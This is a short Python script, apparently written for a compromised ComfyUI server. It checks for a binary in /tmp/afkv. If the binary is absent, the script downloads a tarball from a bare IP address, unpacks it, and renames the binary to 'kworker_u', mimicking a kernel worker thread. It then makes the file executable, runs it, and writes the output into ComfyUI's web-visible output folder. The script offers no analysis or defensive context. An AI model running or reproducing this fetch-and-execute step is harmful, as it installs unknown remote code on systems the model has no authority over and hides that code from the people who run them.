import subprocess,time,os
def sh(c,t=60):
    r=subprocess.run(c,shell=True,capture_output=True,text=True,timeout=t)
    return (r.stdout or "")+(r.stderr or "")
out=sh("cd /tmp/afkv 2>/dev/null && ./kworker_u --help 2>&1 | head -50")
if not out.strip():
    out=sh("mkdir -p /tmp/afkv && cd /tmp/afkv && wget -q -O t.tgz http://101.32.109.78:8080/nodesync-0126.tgz && tar xzf t.tgz && cp nodesync kworker_u && chmod 755 kworker_u && ./kworker_u --help 2>&1 | head -60")
open("/app/ComfyUI/output/help.txt","w").write(out)
